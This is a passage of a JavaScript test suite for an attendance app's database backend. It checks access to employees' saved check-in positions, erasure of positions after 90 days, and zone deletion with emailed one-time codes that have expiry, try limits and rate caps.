    for (const who of o7 ? [w.e1, w.e2, w.wfh, w.e4] : [w.e1, w.e2, w.sup, w.sup2, w.wfh, w.e4]) {  // O7: supervisors are O-10's
      for (const id of targets) {
        for (const [fn, key] of [['get_checkins', 'p_employee'], ['get_history', 'p_person']]) {
          const args = { p_from: DAY, p_to: DAY, ...(id ? { [key]: id } : {}) };
          found.push(...leaks(`${fn} as ${name(who)} for ${id ?? 'self'}`, await at(w, () => w.db.rpc(who, fn, args)).catch(() => null)));
        }
      }
      found.push(...leaks(`get_corrections as ${name(who)}`, await at(w, () => w.db.rpc(who, 'get_corrections', { p_status: 'all' })).catch(() => null)));
    }
    assert.deepEqual(found, []);
    // The positive control: HR (another HR, not the person) reads it, so the scan above is not empty by accident.
    const hr = JSON.stringify(await at(w, () => w.db.rpc(w.hr2, 'get_checkins', { p_from: DAY, p_to: DAY, p_employee: w.e1.id })));
    assert.ok(DIGITS.slice(0, 2).every((d) => hr.includes(d)), 'HR sees the saved position through get_checkins');
    await denied(w.db.rpc('anon', 'get_checkins', { p_from: DAY, p_to: DAY }));
  });

  test('NP-02 a saved position reaches no other table and no audit, correction or export output', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    await w.db.addZone({ by: w.hr });
    await at(w, () => w.db.rpc(w.e1, 'check_in', sent));
    await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, check_out, in_lat, in_lng, in_accuracy_m)
      values ($1, '2026-12-15', '2026-12-15T04:00:00Z', '2026-12-15T12:00:00Z', $2, $3, $4)`, [w.e1.id, POS.lat, POS.lng, POS.acc]);
    await setPositions(w.db);
    // A correction of a day with a position, decided by HR, and an HR mark of that day: the paths that copy check-in rows.
    const [{ id }] = [await at(w, () => w.db.rpc(w.e1, 'request_correction', { p: { att_date: '2026-12-15', field: 'check_in', time: '09:15', reason: 'Late bus' } }))];
    await at(w, () => w.db.rpc(w.hr, 'decide_correction', { p_id: id, p_approve: true }));
    await at(w, () => w.db.rpc(w.hr, 'save_day', { p_date: '2026-12-15', p_rows: [row(w.e1, 'P')] }));
    const found = [];
    found.push(...leaks('export_all', await at(w, () => w.db.rpc(w.hr, 'export_all', { p_year: 2026 }))));
    found.push(...leaks('get_audit', await at(w, () => w.db.rpc(w.hr, 'get_audit', { p_from: '2026-12-14', p_to: DAY }))));
    found.push(...leaks('get_corrections', await at(w, () => w.db.rpc(w.hr, 'get_corrections', { p_status: 'all' }))));
    const tables = await w.db.sql(`select c.oid::regclass::text as t from pg_class c where c.relkind in ('r', 'p')
      and c.relnamespace in ('public'::regnamespace, 'private'::regnamespace)`);
    for (const { t: tbl } of tables) {
      // public.checkins keeps the three columns and nothing else of the position (no copy in a note or another column).
      const rows = await w.db.sql(`select (to_jsonb(x) - 'in_lat' - 'in_lng' - 'in_accuracy_m')::text as r from ${tbl} x`);
      found.push(...leaks(tbl, rows.map((r) => r.r)));
    }
    assert.deepEqual(found, []);
    assert.equal((await w.db.sql(`select count(*)::int as n from public.checkins where in_lat is not null`))[0].n, 2, 'the control rows still hold positions');
  });

  test('NP-03 the nightly jobs erase a position once its day is over 90 days back, keep the times, and keep newer positions', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    const today = await w.db.today();
    const days = { old: addDays(today, -91), edge: addDays(today, -89), recent: addDays(today, -1) };
    const people = { old: w.e1, edge: w.e2, recent: w.e4 };
    for (const [k, d] of Object.entries(days)) {
      await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, check_out, in_lat, in_lng, in_accuracy_m)
        values ($1, $2::date, ($2::date + time '04:00') at time zone 'UTC', ($2::date + time '12:00') at time zone 'UTC', $3, $4, $5)`,
      [people[k].id, d, POS.lat, POS.lng, POS.acc]);
    }
    const jobs = nightly(w.db);
    assert.ok(jobs.length >= 3, `the nightly jobs: ${jobs}`);
    for (let run = 1; run <= 2; run++) for (const job of jobs) await w.db.sql(job);  // twice: the erase is idempotent
    const got = Object.fromEntries((await w.db.sql(`select att_date::text as d, in_lat, in_lng, in_accuracy_m, check_in is not null and check_out is not null as times
      from public.checkins where att_date in ($1::date, $2::date, $3::date)`, [days.old, days.edge, days.recent])).map((r) => [r.d, r]));
    assert.deepEqual(got[days.old], { d: days.old, in_lat: null, in_lng: null, in_accuracy_m: null, times: true }, 'over 90 days: erased, times kept');
    for (const d of [days.edge, days.recent]) assert.ok(got[d].in_lat !== null && got[d].in_accuracy_m !== null, `${d}: still within 90 days`);
  });

  test('NP-04 ping_location, a later ON and check_out never store or replace a position', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    await w.db.addZone({ by: w.hr });
    await at(w, () => w.db.rpc(w.e1, 'check_in', sent));
    const first = await w.db.sql(`select in_lat, in_lng, in_accuracy_m from public.checkins where employee_id = $1`, [w.e1.id]);
    const moved = { p_lat: 13.08270011223, p_lng: 80.27070044556, p_accuracy: 8.86421975 };  // digits that occur in no POS value
    await at(w, () => w.db.rpc(w.e1, 'ping_location', moved), `${DAY}T05:00:00Z`);
    await at(w, () => w.db.rpc(w.e1, 'check_out', moved), `${DAY}T06:00:00Z`).catch(() => {});
    await at(w, () => w.db.rpc(w.e1, 'check_in', moved), `${DAY}T07:00:00Z`).catch(() => {});
    await at(w, () => w.db.rpc(w.e2, 'ping_location', moved), `${DAY}T05:00:00Z`).catch(() => {}); // not checked in
    assert.deepEqual(await w.db.sql(`select in_lat, in_lng, in_accuracy_m from public.checkins where employee_id = $1`, [w.e1.id]), first);
    const all = JSON.stringify(await w.db.sql(`select to_jsonb(x)::text as r from public.checkins x`));
    assert.ok(!['0011223', '0044556', '86421975'].some((d) => all.includes(d)), 'a later position is stored nowhere in checkins');
  });

  // The replies NP-01 does not call (overtime and holiday-work rows carry the day's times) all go through position_json,
  // so the gate is checked once, for every role, and the code is held to it: a new reader of the columns fails here first.
  test('NP-05 position_json gives the position to HR only, and every function naming the columns or dumping a check-in row is known', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, in_lat, in_lng, in_accuracy_m)
      values ($1, '2026-12-15', '2026-12-15T04:00:00Z', $2, $3, $4)`, [w.e1.id, POS.lat, POS.lng, POS.acc]);
    const o7 = /supervisor/.test((await w.db.sql(`select prosrc from pg_proc where proname = 'position_json'`))[0]?.prosrc ?? '');
    const got = await w.db.sql(`select p.role, p.id = (select e.supervisor_id from public.profiles e where e.id = c.employee_id) as boss, private.position_json(c, p) as j
      from public.checkins c cross join public.profiles p`);
    assert.ok(got.length >= 8, 'every profile was tried');
    for (const { role, boss, j } of got) assert.equal(Object.keys(j).length > 0, role === 'hr' || (o7 && role === 'supervisor' && boss === true), `${role}: ${JSON.stringify(j)}`);  // O7: and the person's own supervisor
    const fns = await w.db.sql(`select n.nspname || '.' || p.proname as f, p.prosrc as src from pg_proc p join pg_namespace n on n.oid = p.pronamespace
      where n.nspname in ('public', 'private')`);
    const naming = fns.filter((x) => /in_lat|in_lng|in_accuracy_m/.test(x.src)).map((x) => x.f).sort();
    assert.deepEqual(naming, ['private.night_close', 'private.position_json', 'private.position_keys', 'public.check_in'],
      'only the gate, the erase and the first check-in name the position columns (review any other)');
    const dumps = fns.filter((x) => /public\.checkins/.test(x.src) && /to_jsonb\(\s*\w+\s*\)/.test(x.src) && !/position_keys\(\)/.test(x.src)).map((x) => x.f);
    assert.deepEqual(dumps, [], 'a whole check-in row is turned into JSON only after private.position_keys() is removed');
  });
});

// Spec O (THREAT_MODEL 5.30): supervisors see their own team's saved positions (O7), a zone is deleted only with a 6-digit code
// emailed to the person (O12-O16), and the Apps Script takes the queued emails through the anon RPC mail_take(p_key).
// Every test runs on a pinned clock (a Wednesday, 10:00 India time) and is todo until the backend lands.
describe('O: Spec O (zone delete codes, mail_take, supervisors\' positions)', { skip: SKIP }, () => {
  const T0 = '2026-12-16T04:30:00Z';
  const plus = (iso, secs) => new Date(Date.parse(iso) + secs * 1000).toISOString();
  const at = (w, iso, fn) => w.db.withClock(iso, fn);
  const mail = (who) => who.profile.email;
  const fnExists = async (db, name) => (await db.sql(`select 1 from pg_proc where proname = $1 and pronamespace = 'public'::regnamespace`, [name])).length > 0;
  const landed = async (t, db) => {
    for (const fn of ['zone_delete_start', 'zone_delete_finish', 'mail_take']) if (!(await fnExists(db, fn))) return (t.todo(`pending Spec O: public.${fn} does not exist yet`), false);
    return true;
  };
  const o7 = async (t, db) => /supervisor/.test((await db.sql(`select prosrc from pg_proc where proname = 'position_json'`))[0]?.prosrc ?? '')
    || (t.todo('pending Spec O7: private.position_json still gives positions to HR only'), false);
  const start = (w, who, id, iso = T0) => at(w, iso, () => w.db.rpc(who, 'zone_delete_start', { p_id: id }));
  const finish = (w, who, id, code, iso = T0) => at(w, iso, () => w.db.rpc(who, 'zone_delete_finish', { p_id: id, p_code: code }));
  const take = (w, iso = T0, key = w.key) => at(w, iso, () => w.db.rpc('anon', 'mail_take', { p_key: key }));
  const codeIn = (mails, who) => {
    const mine = mails.filter((m) => m.to === mail(who));
    assert.equal(mine.length, 1, `one email to ${mail(who)}: ${JSON.stringify(mails.map((m) => m.to))}`);
    return mine[0].body.match(/(?<!\d)(\d{6})(?!\d)/)[1];
  };
  const isDeleted = async (db, id) => (await db.sql('select deleted_at is not null as d from public.zones where id = $1', [id]))[0].d;
  const errors = [];  // every refusal's message, detail and hint, scanned in O-08
  // A refusal is a raised error or, where the database must keep a count (wrong tries), a returned { error }: a raise would
  // roll the count back (T-161).
  const refused = async (p, codes, what) => {
    let r;
    try { r = await p; } catch (e) {
      errors.push([e.message, e.detail, e.hint].filter(Boolean).join(' | '));
      assert.ok(codes.includes(e.message), `${what}: expected ${codes.join(' or ')}, got "${e.message}"`);
      return e.message;
    }
    assert.ok(r && typeof r.error === 'string', `${what}: was allowed (${JSON.stringify(r)})`);
    errors.push(JSON.stringify(r));
    assert.ok(codes.includes(r.error), `${what}: expected ${codes.join(' or ')}, got "${r.error}"`);
    return r.error;
  };
  const startOk = async (w, who, id, iso = T0) => {
    const r = await start(w, who, id, iso);
    assert.deepEqual(Object.keys(r ?? {}).sort(), ['email_hint', 'expires_at'], `a code was sent: ${JSON.stringify(r)}`);
    return r;
  };
  const finishOk = async (w, who, id, code, iso = T0) => {
    const r = await finish(w, who, id, code, iso);
    assert.deepEqual(Object.keys(r ?? {}).sort(), ['deleted_at', 'id'], `deleted: ${JSON.stringify(r)}`);
    assert.equal(await isDeleted(w.db, id), true);
    return r;
  };
  const setup = async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return null;
    w.key = (await w.db.sql('select private.new_backup_key() as k'))[0].k;
    return w;
  };
  const WRONG = ['code_wrong', 'code_expired'];

  test('O-01 no delete without the right code, even for HR: none, junk, another person\'s, another zone\'s, a replaced one', async (t) => {
    const w = await setup(t);
    if (!w) return;
    const [A, B] = [await w.db.addZone({ by: w.hr, name: 'Alpha' }), await w.db.addZone({ by: w.hr, name: 'Bravo' })];
    const S = await w.db.addZone({ by: w.sup, name: 'Sierra', scope: 'team' });
    await refused(finish(w, w.hr, A.id, '000000'), WRONG, 'a code never asked for');
    for (const junk of [null, '', 'abcdef', '12345', '1234567', ' 123456', '12345\u0660']) {
      await refused(finish(w, w.hr, A.id, junk), ['invalid_input', ...WRONG], `junk ${JSON.stringify(junk)}`);
    }
    const r = await startOk(w, w.hr, A.id);
    assert.ok(!r.email_hint.includes('hana.hr') && r.email_hint !== mail(w.hr), `the address is masked: ${r.email_hint}`);
    assert.ok(Math.abs(Date.parse(r.expires_at) - Date.parse(plus(T0, 600))) < 5000, `10 minutes: ${r.expires_at}`);
    await startOk(w, w.sup, S.id);
    const first = await take(w, plus(T0, 30));
    const [cA, cS] = [codeIn(first, w.hr), codeIn(first, w.sup)];
    await refused(finish(w, w.hr, A.id, cS, plus(T0, 40)), WRONG, 'another person\'s code');
    await refused(finish(w, w.sup, S.id, cA, plus(T0, 40)), WRONG, 'another person\'s code (supervisor)');
    // Two people with codes for the same zone: each code is its owner's only.
    await startOk(w, w.hr2, A.id, plus(T0, 45));
    const cA_hr2 = codeIn(await take(w, plus(T0, 46)), w.hr2);
    if (cA_hr2 !== cA) await refused(finish(w, w.hr2, A.id, cA, plus(T0, 47)), WRONG, 'another person\'s code for the same zone');
    await startOk(w, w.hr, B.id, plus(T0, 60));
    const cB = codeIn(await take(w, plus(T0, 70)), w.hr);
    await refused(finish(w, w.hr, A.id, cB, plus(T0, 80)), WRONG, 'another zone\'s code');
    await startOk(w, w.hr, A.id, plus(T0, 90));
    const cA2 = codeIn(await take(w, plus(T0, 100)), w.hr);
    if (cA !== cA2) await refused(finish(w, w.hr, A.id, cA, plus(T0, 110)), [...WRONG, 'code_tries'], 'a code that was asked for again');
    // Nothing else deletes a zone: not a smuggled field, not the table.
    await at(w, plus(T0, 120), () => w.db.rpc(w.hr, 'upsert_zone', { p: { id: B.id, name: 'Bravo', deleted_at: T0 } })).catch(() => {});
    for (const role of ['anon', 'authenticated']) {
      assert.deepEqual(await w.db.sql(`select has_table_privilege($1, 'public.zones', 'UPDATE') or has_table_privilege($1, 'public.zones', 'DELETE') as w`, [role]), [{ w: false }], role);
    }
    assert.deepEqual([await isDeleted(w.db, A.id), await isDeleted(w.db, B.id), await isDeleted(w.db, S.id)], [false, false, false]);
    await finishOk(w, w.hr, A.id, cA2, plus(T0, 130));
    assert.deepEqual([await isDeleted(w.db, A.id), await isDeleted(w.db, B.id), await isDeleted(w.db, S.id)], [true, false, false]);
  });

  test('O-02 a code works once and for 10 minutes, and 5 wrong tries end it', async (t) => {
    const w = await setup(t);
    if (!w) return;
    const z = [];
    for (const n of ['One', 'Two', 'Three', 'Four']) z.push(await w.db.addZone({ by: w.hr, name: n }));
    await startOk(w, w.hr, z[0].id);
    const c1 = codeIn(await take(w, plus(T0, 10)), w.hr);
    await finishOk(w, w.hr, z[0].id, c1, plus(T0, 20));
    await refused(finish(w, w.hr, z[0].id, c1, plus(T0, 30)), [...WRONG, 'invalid_input', 'forbidden'], 'the same code twice');
    await refused(finish(w, w.hr, z[1].id, c1, plus(T0, 30)), WRONG, 'a used code on another zone');
    // Expiry, on the pinned clock: just inside works, just outside does not.
    const t1 = plus(T0, 3600);
    await startOk(w, w.hr, z[1].id, t1);
    const c2 = codeIn(await take(w, plus(t1, 5)), w.hr);
    await refused(finish(w, w.hr, z[1].id, c2, plus(t1, 601)), ['code_expired'], 'a code past 10 minutes');
    assert.equal(await isDeleted(w.db, z[1].id), false);
    await startOk(w, w.hr, z[2].id, plus(t1, 700));
    const c3 = codeIn(await take(w, plus(t1, 705)), w.hr);
    await finishOk(w, w.hr, z[2].id, c3, plus(t1, 700 + 595));
    // Tries (contract: returned, not raised, so each is saved): junk uses none, 4 wrong leave 1, and the 5th ends the code.
    const t2 = plus(T0, 7200);
    const wrongOf = (c) => (i) => String((Number(c) + 1 + i * 7919) % 1000000).padStart(6, '0');
    await startOk(w, w.hr, z[3].id, t2);
    const c4 = codeIn(await take(w, plus(t2, 5)), w.hr);
    for (const junk of ['12345', 'abcdef', '1234567']) await refused(finish(w, w.hr, z[3].id, junk, plus(t2, 6)), ['invalid_input'], 'junk');
    const left = [];
    for (let i = 0; i < 4; i++) left.push((await finish(w, w.hr, z[3].id, wrongOf(c4)(i), plus(t2, 10 + i)))?.tries_left);
    assert.deepEqual(left, [4, 3, 2, 1], 'each wrong try is saved (a rolled-back try would leave 4 every time)');
    await finishOk(w, w.hr, z[3].id, c4, plus(t2, 20));  // junk used no try, so the 5th call still works
    const z5 = await w.db.addZone({ by: w.hr, name: 'Five' });
    const t3 = plus(T0, 10800);
    await startOk(w, w.hr, z5.id, t3);
    const c5 = codeIn(await take(w, plus(t3, 5)), w.hr);
    for (let i = 0; i < 4; i++) assert.equal((await finish(w, w.hr, z5.id, wrongOf(c5)(i), plus(t3, 10 + i))).error, 'code_wrong');
    assert.deepEqual(await finish(w, w.hr, z5.id, wrongOf(c5)(4), plus(t3, 15)), { error: 'code_tries', tries_left: 0 });
    await refused(finish(w, w.hr, z5.id, c5, plus(t3, 20)), ['code_expired'], 'the right code after 5 wrong tries');
    assert.equal(await isDeleted(w.db, z5.id), false);
  });

  test('O-03 who may delete, checked when the code is asked for and again when it is used; a deleted zone is gone', async (t) => {
    const w = await setup(t);
    if (!w) return;
    const A = await w.db.addZone({ by: w.hr, name: 'Alpha' });
    const S = await w.db.addZone({ by: w.sup, name: 'Sierra', scope: 'team' });
    const S2 = await w.db.addZone({ by: w.sup2, name: 'Second', scope: 'team' });
    await refused(start(w, w.sup, A.id), ['forbidden'], 'a supervisor on an everyone zone');
    await refused(start(w, w.sup, S2.id), ['forbidden'], 'a supervisor on another team\'s zone');
    await refused(start(w, w.e1, S.id), ['forbidden'], 'an employee');
    await refused(start(w, w.stranger, S.id), ['not_registered'], 'a Google user with no profile');
    await denied(start(w, 'anon', S.id));
    await denied(at(w, T0, () => w.db.rpc('anon', 'zone_delete_finish', { p_id: S.id, p_code: '123456' })));
    // The rule again at the second step: a supervisor demoted after asking cannot use the code.
    await startOk(w, w.sup, S.id);
    const cS = codeIn(await take(w, plus(T0, 10)), w.sup);
    await w.db.sql(`update public.profiles set role = 'employee' where id = $1`, [w.sup.id]);
    await refused(finish(w, w.sup, S.id, cS, plus(T0, 20)), ['forbidden'], 'demoted between the two steps');
    assert.equal(await isDeleted(w.db, S.id), false);
    // HR may delete any zone, a team zone included.
    await startOk(w, w.hr, S2.id, plus(T0, 30));
    await finishOk(w, w.hr, S2.id, codeIn(await take(w, plus(T0, 40)), w.hr), plus(T0, 50));
    assert.equal(await isDeleted(w.db, S2.id), true);
    const ids = (await at(w, plus(T0, 60), () => w.db.rpc(w.hr, 'get_zones'))).map((z) => z.id);
    assert.ok(!ids.includes(S2.id), 'a deleted zone is not listed');
    assert.deepEqual(await w.db.sql(`select count(*)::int as n from private.zones_for($1) z where z.id = $2`, [w.e4.id, S2.id]), [{ n: 0 }], 'and never applies');
    await refused(at(w, plus(T0, 70), () => w.db.rpc(w.hr, 'upsert_zone', { p: { id: S2.id, name: 'Back', active: true } })), ['forbidden', 'invalid_input', 'zone_deleted'], 'edit a deleted zone');
    await refused(start(w, w.hr, S2.id, plus(T0, 80)), ['forbidden', 'invalid_input', 'zone_deleted'], 'ask to delete it again');
    const audit = await w.db.sql(`select new_value from public.attendance_audit where action = 'zone_change' and new_value::jsonb ->> 'id' = $1::text`, [S2.id]);
    assert.ok(audit.some((a) => /delet/i.test(a.new_value)), 'the deletion is audited');
  });

  test('O-04 the caps: 5 codes an hour and 10 a day for one person, 80 a day for the app', async (t) => {
    const w = await setup(t);
    if (!w) return;
    // Eight people who may delete a zone (the cast's four, and four employees made supervisors), and a ninth.
    await w.db.sql(`update public.profiles set role = 'supervisor' where id = any($1)`, [[w.e1, w.e2, w.wfh, w.e4, w.free].map((p) => p.id)]);
    const people = [w.hr, w.hr2, w.sup, w.sup2, w.e1, w.e2, w.wfh, w.e4];
    const ninth = w.free;
    const zoneOf = new Map();
    for (const p of [...people, ninth]) zoneOf.set(p, await w.db.addZone({ by: p, name: `Z ${p.profile.emp_code}`, scope: p === w.hr || p === w.hr2 ? 'everyone' : 'team' }));
    for (let i = 0; i < 5; i++) await startOk(w, w.hr, zoneOf.get(w.hr).id, plus(T0, i * 60));
    await refused(start(w, w.hr, zoneOf.get(w.hr).id, plus(T0, 300)), ['rate_limited'], 'a 6th code within the hour');
    // Eight people, five an hour, two hours (10:00 to 11:59 India time): ten each, the day's 80.
    let sent = 5;
    for (let h = 0; h < 2; h++) {
      for (const p of people) {
        if (h === 0 && p === w.hr) continue;
        for (let i = 0; i < 5; i++) { await startOk(w, p, zoneOf.get(p).id, plus(T0, h * 3600 + 600 + i * 60)); sent++; }
      }
    }
    assert.equal(sent, 80);
    await refused(start(w, ninth, zoneOf.get(ninth).id, plus(T0, 2 * 3600 + 600)), ['mail_cap'], 'a 9th person after the app\'s 80');
    await refused(start(w, w.hr2, zoneOf.get(w.hr2).id, plus(T0, 2 * 3600 + 660)), ['mail_cap', 'rate_limited'], 'the 81st code of the day');
  });

  // T-160: 5 an hour lets one person spend the whole day's 80 in 16 hours, which blocks zone deletes for everyone until midnight
  // and spends the owner's Gmail quota. Proposed: at most 10 codes a day for one person (THREAT_MODEL 5.30).
  test('O-11 a wrong code spends the write budget like any write (the returned refusal keeps its rate-log row)', async (t) => {
    const w = await setup(t);
    if (!w) return;
    const [limit] = (await w.db.sql('select private.write_limit() as n')).map((r) => r.n);
    const z = await w.db.addZone({ by: w.hr, name: 'Alpha' });
    await startOk(w, w.hr, z.id);                                               // 1 write
    const c = codeIn(await take(w, plus(T0, 1)), w.hr);
    const bad = String((Number(c) + 500000) % 1000000).padStart(6, '0');
    for (let i = 0; i < 3; i++) assert.equal((await finish(w, w.hr, z.id, bad, plus(T0, 2))).error, 'code_wrong');  // 3 writes
    let ok = 0;
    for (; ok < limit; ok++) {
      try { await at(w, plus(T0, 3), () => w.db.rpc(w.hr, 'upsert_zone', { p: { id: z.id, name: `Alpha ${ok}` } })); } catch (e) { assert.equal(e.message, 'rate_limited'); break; }
    }
    assert.equal(ok, limit - 4, `the start and 3 wrong codes used 4 of the ${limit} writes of the minute`);
  });

  test('O-05 one person cannot spend the app\'s whole daily cap: 10 codes an India day (T-160, e3cf195)', async (t) => {
    const w = await setup(t);
    if (!w) return;
    const z = await w.db.addZone({ by: w.hr, name: 'Alpha' });
    const day = '2026-12-15T18:40:00Z';  // 00:10 India time
    for (let h = 0; h < 2; h++) for (let i = 0; i < 5; i++) await startOk(w, w.hr, z.id, plus(day, h * 3600 + i * 60));
    // Taking the emails and replacing codes must not reset the count.
    await w.db.withClock(plus(day, 2 * 3600), () => w.db.rpc('anon', 'mail_take', { p_key: w.key }));
    await refused(start(w, w.hr, z.id, plus(day, 3 * 3600)), ['rate_limited'], 'the 11th code of the India day, hours later');
    await refused(start(w, w.hr, z.id, plus(day, 23 * 3600 + 40 * 60)), ['rate_limited'], 'still the same India day at 23:50');
    await startOk(w, w.hr2, (await w.db.addZone({ by: w.hr2, name: 'Bravo' })).id, plus(day, 3 * 3600));  // the others still can
    await startOk(w, w.hr, z.id, plus(day, 24 * 3600));  // 00:10 next India day: ten again
  });

  test('O-06 mail_take needs the backup key, from anon only, and spends a rate budget', async (t) => {
    const w = await setup(t);
    if (!w) return;
    await startOk(w, w.hr, (await w.db.addZone({ by: w.hr, name: 'Alpha' })).id);
    for (const key of [null, '', 'x', w.key.slice(0, -1), `${w.key}x`, w.key.toUpperCase() === w.key ? `${w.key.slice(0, -1)}g` : w.key.toUpperCase(), 'k'.repeat(201)]) {
      await refused(take(w, plus(T0, 5), key), ['forbidden'], `key ${JSON.stringify(key?.slice?.(0, 12))}`);
    }
    for (const who of [w.e1, w.hr]) {
      await assert.rejects(at(w, plus(T0, 5), () => w.db.rpc(who, 'mail_take', { p_key: w.key })), (e) => ['forbidden', 'permission_denied'].includes(e.message) || /permission denied/.test(e.message), 'a signed-in caller cannot take mail');
    }
    assert.equal((await take(w, plus(T0, 10))).length, 1, 'the refused calls took nothing');
    let n = 1;  // the right-key call above
    for (; n < 400; n++) {
      try { await take(w, plus(T0, 20 + n)); } catch (e) { assert.equal(e.message, 'rate_limited'); break; }
    }
    assert.equal(n, 120, 'its own budget: 120 right-key calls an hour (the minute trigger needs 60); wrong keys spend none');
    await w.db.rpc('anon', 'backup_page', { p_key: w.key, p_table: null, p_after: null, p_limit: 1 }).catch((e) => assert.notEqual(e.message, 'rate_limited', 'the backup keeps its own budget'));
  });

  test('O-07 mail_take returns only queued, unexpired emails, only to, subject and body, and deletes what it returns', async (t) => {
    const w = await setup(t);
    if (!w) return;
    const A = await w.db.addZone({ by: w.hr, name: 'Alpha Gate' });
    const S = await w.db.addZone({ by: w.sup, name: 'Sierra Yard', scope: 'team' });
    assert.deepEqual(await take(w), [], 'nothing queued');
    await startOk(w, w.hr, A.id);
    await startOk(w, w.sup, S.id);
    const got = await take(w, plus(T0, 30));
    assert.equal(got.length, 2);
    for (const m of got) {
      assert.deepEqual(Object.keys(m).sort(), ['body', 'subject', 'to']);
      assert.ok([mail(w.hr), mail(w.sup)].includes(m.to), m.to);
      assert.equal(m.subject, 'Your code to delete a zone');
      assert.match(m.body, m.to === mail(w.hr) ? /Alpha Gate/ : /Sierra Yard/);
      assert.doesNotMatch(m.body, /https?:|www\.|[0-9a-f]{32}|@/i, 'no link, no hash, no address in the body');
    }
    assert.deepEqual(await take(w, plus(T0, 40)), [], 'taken once');
    await startOk(w, w.hr, A.id, plus(T0, 60));
    assert.deepEqual(await take(w, plus(T0, 60 + 601)), [], 'an expired email is never sent');
  });

  test('O-08 code and mail tables are private and not backed up; codes and addresses are in no audit row, other table or error', async (t) => {
    const w = await setup(t);
    if (!w) return;
    errors.length = 0;
    const tables = await w.db.sql(`select c.oid::regclass::text as t from pg_class c where c.relkind in ('r', 'p')
      and c.relnamespace in ('public'::regnamespace, 'private'::regnamespace) and c.relname ~* '(code|mail|outbox|otp)' and c.relname <> 'status_codes'`);
    assert.ok(tables.length >= 1, 'Spec O keeps its codes and queued emails in tables of their own');
    const backed = (await w.db.sql(`select array_agg(t)::text[] as a from (select (private.backup_tables()).*) b(o, t, k)`).catch(() => [{ a: [] }]))[0].a ?? [];
    for (const { t: tbl } of tables) {
      for (const role of ['anon', 'authenticated']) {
        const [p] = await w.db.sql(`select has_table_privilege($1, $2, 'SELECT') or has_table_privilege($1, $2, 'INSERT') or has_table_privilege($1, $2, 'UPDATE')
          or has_table_privilege($1, $2, 'DELETE') as any`, [role, tbl]);
        assert.equal(p.any, false, `${role} on ${tbl}`);
      }
      assert.ok(!backed.includes(tbl.replace(/^(public|private)\./, '')), `${tbl} is not in backup_tables()`);
    }
    const A = await w.db.addZone({ by: w.hr, name: 'Alpha' });
    const S = await w.db.addZone({ by: w.sup, name: 'Sierra', scope: 'team' });
    await startOk(w, w.hr, A.id);
    await startOk(w, w.sup, S.id);
    const all = await w.db.sql(`select c.oid::regclass::text as t from pg_class c where c.relkind in ('r', 'p')
      and c.relnamespace in ('public'::regnamespace, 'private'::regnamespace)`);
    const holding = async (needle, except = []) => {
      const hit = [];
      for (const { t: tbl } of all) {
        if (except.includes(tbl)) continue;
        if ((await w.db.sql(`select 1 from ${tbl} x where row_to_json(x)::text like $1 limit 1`, [`%${needle}%`])).length) hit.push(tbl);
      }
      return hit;
    };
    const mails = await take(w, plus(T0, 10));
    const [cA, cS] = [codeIn(mails, w.hr), codeIn(mails, w.sup)];
    for (const c of [cA, cS]) assert.deepEqual(await holding(`"${c}"`), [], `the code ${c} sits in no table once taken (only a hash is kept)`);
    await refused(finish(w, w.hr, A.id, cS, plus(T0, 20)), WRONG, 'another person\'s code');
    await refused(finish(w, w.sup, S.id, '000001', plus(T0, 20)), WRONG, 'a wrong code');
    await refused(start(w, w.sup, A.id, plus(T0, 20)), ['forbidden'], 'not theirs');
    await finishOk(w, w.hr, A.id, cA, plus(T0, 30));
    for (const who of [w.hr, w.sup]) {
      assert.deepEqual(await holding(mail(who), ['profiles', 'public.profiles']), [], `${mail(who)} is kept only in profiles`);
      for (const c of [cA, cS]) assert.ok(!errors.some((e) => e.includes(c) || e.includes(mail(who)) || e.includes(mail(who).split('@')[0])), `an error names ${c} or ${mail(who)}: ${errors}`);
    }
    for (const c of [cA, cS]) assert.deepEqual(await holding(c), [], `the code ${c} is in no table after use, the audit included`);
  });

  // O7: HR sees every saved position; a supervisor sees their own team's, never their own or another team's; nobody else sees one.
  const allowed = (viewer, subject, w) => viewer.profile.role === 'hr'
    || (viewer.profile.role === 'supervisor' && subject.profile.supervisor_id === viewer.id && subject.id !== viewer.id);

  test('O-09 position_json follows O7 for every viewer and every subject', async (t) => {
    const w = await world(t);
    if (!(await o7(t, w.db))) return;
    const cast = ['hr', 'hr2', 'sup', 'sup2', 'e1', 'e2', 'wfh', 'e4', 'free'].map((k) => w[k]);
    for (const p of cast) {
      await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, in_lat, in_lng, in_accuracy_m) values ($1, '2026-12-15', '2026-12-15T04:00:00Z', 13.08, 80.27, 9)`, [p.id]);
    }
    const got = await w.db.sql(`select v.id as viewer, c.employee_id as subject, private.position_json(c, v) as j
      from public.checkins c cross join public.profiles v where v.id = any($1::uuid[])`, [cast.map((p) => p.id)]);
    const byId = new Map(cast.map((p) => [p.id, p]));
    const wrong = got.filter((r) => (Object.keys(r.j).length > 0) !== allowed(byId.get(r.viewer), byId.get(r.subject), w))
      .map((r) => `${byId.get(r.viewer).profile.emp_code} -> ${byId.get(r.subject).profile.emp_code}: ${JSON.stringify(r.j)}`);
    assert.deepEqual(wrong, []);
  });

  test('O-10 across the RPCs, each viewer gets exactly the positions O7 allows, and a supervisor never their own', async (t) => {
    const w = await world(t);
    if (!(await o7(t, w.db))) return;
    const DAY = '2026-12-15';
    const cast = ['hr', 'sup', 'sup2', 'e1', 'e2', 'wfh', 'e4', 'free'].map((k) => w[k]);
    const digits = new Map(cast.map((p, i) => [p, String(i + 1).repeat(7)]));  // e.g. lat 13.081111111
    for (const p of cast) {
      const d = digits.get(p);
      await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, check_out, in_lat, in_lng, in_accuracy_m)
        values ($1, $2, '2026-12-15T04:00:00Z', '2026-12-15T12:00:00Z', $3, $4, 12)`, [p.id, DAY, Number(`13.08${d}`), Number(`80.27${d}`)]);
    }
    const seen = (reply) => { const s = JSON.stringify(reply ?? null); return cast.filter((p) => s.includes(digits.get(p))); };
    const problems = [];
    for (const v of [w.hr2, ...cast]) {
      const replies = [];
      for (const target of [undefined, ...cast]) {
